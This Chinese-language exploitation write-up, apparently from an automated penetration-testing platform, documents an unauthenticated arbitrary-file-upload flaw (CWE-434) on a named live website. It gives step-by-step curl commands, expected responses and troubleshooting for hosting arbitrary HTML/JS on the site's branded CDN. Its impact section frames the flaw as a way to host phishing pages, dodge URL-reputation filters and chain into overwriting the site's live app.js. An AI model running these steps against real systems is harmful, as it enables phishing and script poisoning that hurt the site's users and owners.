# 零鉴权任意类型上传 → 品牌 CDN 原样 HTML 托管 (CWE-434)

## 一、结论与原理

`POST /upload/user` 是 SPA 前端「用户头像/媒体上传」真正在用的接口，实现上有三处缺失：

1. **不校验身份**：不传 Cookie / Authorization / CSRF token 也返回 200（实测无任何认证头）；
2. **不校验内容类型**：`text/html` 直接放行，不按魔数/图片解码校验（`.html/.svg/.txt` 原样落盘）；
3. **对象键服务端生成、扩展名与 Content-Type 保留**：落点由服务端拼成
   `user/<type>/<yyyy-mm-dd-HH-MM-SS><8位随机>.<原扩展名>`，公开桶经 CDN 可匿名读，
   CDN 又按扩展名回 `Content-Type`，于是 `.html` 以 `text/html` 渲染。

结果：任何人可把任意 HTML/JS 内容托管在**平台品牌 CDN 域**上。

> 危害边界（不要夸大）：CDN 域与主站是**不同源**，因此这不是同源存储型 XSS，拿不到主站
> localStorage/cookie；实际风险是「钓鱼落地页 / 恶意内容分发 / 借品牌域名信誉规避 URL 信誉检测」，
> 以及与前端包投毒配合做落地页。定级 low（若品牌域被安全厂商拉黑影响会放大，可提到 medium）。
>
> 对象 key 由服务端生成（请求体里没有 path/key 字段）→ **无法**覆盖入口引用的 app.js。
> 覆盖类需求走同站 `/upload/file`（path 可控），但该端点 2026-11-11 已因 OSS AccessKey
> 被禁用而返回 500（InvalidAccessKeyId），复用前先确认 AK 是否恢复。
>
> 与本站 `/upload/file` 的区别（别混用）：
>
> | | `/upload/user`（本条） | `/upload/file` |
> |---|---|---|
> | 对象键 | 服务端生成，不可控 | `path` 字段完全可控 → 可覆盖线上 app.js |
> | 扩展名 | 保留原始扩展名 | 由 filename/path 决定 |
> | Content-Type | 按扩展名原样回（html→text/html） | 同上 |
> | 主要用途 | 恶意内容托管 | 全站静态资源投毒 |
> | 当前状态 | 2026-11-11 仍可写并公网可读 | 同日 500（AK 被禁用） |

## 二、前置条件

- 目标可达（有代理的环境必须 `--noproxy '*'`）；本地 DNS 若把域名解析成 `::1`，用
  `--resolve <域名>:443:<源站IP>` 或走平台代理；
- 无需账号、无需任何认证头；
- multipart 字段：`file`（文件）、`type`（对象路径第一段，实测 `avatar` 可用）、
  `width` / `height` / `size`（业务元数据，随便给合法整数即可）；
- 写入依赖服务端 OSS AccessKey 有效（同一 AK 的 `/upload/file` 已因 InvalidAccessKeyId 500，
  `/upload/user` 当天仍可用，但 AK 随时可能被封）。

## 三、复现步骤

### 0) 判活（可选，用来排除鉴权/路由假阴性）

```bash
# 方法允许集，且无 401/WWW-Authenticate
curl -skS --noproxy '*' -i -X OPTIONS 'https://<TARGET>/upload/user'
# 期望：HTTP/2 200，allow: POST,OPTIONS，vary: Origin,...（无 CORS ACAO）

# 只给 type 不给 file → 应进到 Spring @RequestPart 字段校验
curl -skS --noproxy '*' -X POST 'https://<TARGET>/upload/user' \
  -F 'type=avatar'
# 期望：HTTP 500 application/json
# {"code":-1,"error":"The system is busy, please try again later.","message":"Required request part 'file' is not present"}
# 出现这个说明匿名请求已过鉴权层，不是被 401/403 挡住
```

### 1) 造探针（唯一标记，便于回读比对）

```bash
printf '<html><body>kbprobe-%s<script>alert(1)</script></body></html>' "$(date +%s)" > probe.html
wc -c probe.html
```

### 2) 匿名上传

```bash
curl -skS --noproxy '*' -X POST 'https://<TARGET>/upload/user' \
  -F 'file=@probe.html;filename=kbprobe.html;type=text/html' \
  -F 'type=avatar' \
  -F 'width=300' -F 'height=300' -F 'size=300'
```

期望（实测形态）：

```
HTTP/2 200
server: cloudflare
content-type: text/plain;charset=UTF-8
x-content-type-options: nosniff        # 注意：这只是 API 响应头
x-frame-options: DENY                  # 同上，不影响 CDN 上的对象

https://<CDN>/user/avatar/2026-11-11-02-36-27qPhrGVHd.html
```

响应体就是一行 URL，没有任何 JSON 包装（实测另一对象：`2026-11-11-02-34-15ckbtiuVf.html`）。

### 3) 回读（必须带随机查询串）

```bash
TS=$(date +%s)
curl -skS --noproxy '*' -D got.hdr -o got.bin \
  "https://<CDN>/user/avatar/<返回的文件名>.html?cb=$TS"
cat got.hdr
cmp probe.html got.bin && echo HOSTED-IDENTICAL
sha256sum probe.html got.bin
```

期望（实测形态）：

```
HTTP/2 200
server: Tengine
content-type: text/html
content-length: 147
etag: "C763FFEAA8C5D8240349F2D66704D0C5"
x-oss-request-id: 6AF45E547790C838350205A0
x-oss-object-type: Normal
cache-control: max-age=604800
via: cache10.l2cn9466[...], kunlun2.cn9764[...]   # 阿里云 CDN

<html><body>...<script>...</script></body></html>
HOSTED-IDENTICAL
```

### 4) 成立判据（三条同时满足才算数）

1. 上传返回 200，响应体是一条 `https://<CDN>/user/<type>/<...>.<ext>`；
2. 回读 200 且 `Content-Type: text/html`；
3. 回读正文与上传文件**字节一致**（`cmp` 无差异 / sha256 相等），
   且响应头里没有 `Content-Disposition: attachment`、没有 `X-Content-Type-Options: nosniff`
   （这两个头任一出现，浏览器就不会渲染，只能算文件托管）。

最稳的一次性验收：真实浏览器（Playwright/Chromium）打开该 URL，看到 `alert(1)` 执行、
页面标题/DOM 是我们写的。上传件里带 `document.title="..."` + DOM 标记，比 alert 更好自动化判定。

## 四、影响说明

- **钓鱼/欺诈落地页**：链接形如 `https://<品牌CDN>/user/avatar/....html`，域名显眼、易被用户与邮件网关放行；
- **规避信誉检测**：复用已被放行的品牌域，比自建新域名更抗 URL/域名黑名单；
- **与前端投毒串链**：`/upload/file` 覆盖 app.js 之后，把受控页面落到本端点，即可在不引入外部可疑域的前提下完成跳转/收集；
- **不建议**在真实用户可访问的品牌域上长期挂恶意页面：留存 7 天（`max-age=604800`）、可被取证回溯。

## 五、失败时的常见原因

1. **扩展名/内容不匹配 → 500**：实测 `filename=*.jpg` 但正文是 HTML/非图片，返回
   500 `No image data present to read`。说明扩展名决定处理分支，`.html` 反而不校验内容 ——
   老老实实按 html 传，不要在这步硬试图片白名单。
2. **走了本地代理**：CDN/网关可能回代理页、403 或旧缓存，出现假阴性；上传与回读都要 `--noproxy '*'`。
   反之，若本地 DNS 把目标解析到 `::1`，直连必然失败，要改用平台代理/`--resolve`。
3. **不带 `?cb=` 回读**：对象 `cache-control: max-age=604800`，同名重复上传后可能读到旧版本，
   要判「本次内容是否真的写进去」必须带随机串（或看 `x-cache: MISS`）。
4. **把 API 响应头当成对象响应头**：`x-content-type-options: nosniff` / `x-frame-options: DENY` 只出现在
   上传接口响应上，CDN 上的对象并没有这些头，别据此误判「浏览器不会渲染」。
5. **以为能拿同源 token**：CDN 与主站不同源；只有当主站 cookie 被显式设成父域才可能带上，本目标不成立。
6. **以为能覆盖 app.js**：本端点不接受 path/key，落点全是「时间戳+随机」，只能新增不能覆盖；
   要做静态资源投毒去 `/upload/file`，且先确认其 OSS AK 没被禁用。
7. **`type` 字段乱填**：它决定对象路径第一段，填了不存在的业务类型可能被拒或落到非预期目录；
   先用 `avatar` 拿到干净基线和落点规则。

## 六、清理

对象 URL 可匿名读，脚本本身没有删除接口时无法自删；测试只放 alert 级探针，不要把真实钓鱼页留在线上。

## 七、验证记录（2026-11-11 task#277 复跑）

- 环境：平台执行机经平台出口代理，curl 独立执行；目标 `https://nanac.memenana.com`，CDN `https://cdn.raex.vip`。
- `OPTIONS /upload/user` → 200，`allow: POST,OPTIONS`，无 401、无 ACAO。
- `POST /upload/user`（仅 type=avatar）→ 500 `Required request part 'file' is not present`（匿名已进入控制器）。
- `GET /user/avatar/2026-11-11-02-34-15ckbtiuVf.html?cb=<random>` → 200，`content-type: text/html`，
  `content-length: 147`，`etag "C763FFEAA8C5D8240349F2D66704D0C5"`，`x-oss-request-id: 6AF45E547790C838350205A0`，
  正文与 2026-11-10 18:34:16 UTC 抓取的上传件（traffic 1794335656-2152）逐字节一致。
- 同桶 `/upload/file` 同日返回 500（OSS InvalidAccessKeyId），说明 AK 已被禁用；
  `/upload/user` 是否还能**新写**未在本轮验证（只读复核的是既有对象）。
- 产物归档：`/opt/artex/data/tasks/277/nanac_uploaduser_20261111T122219Z/`。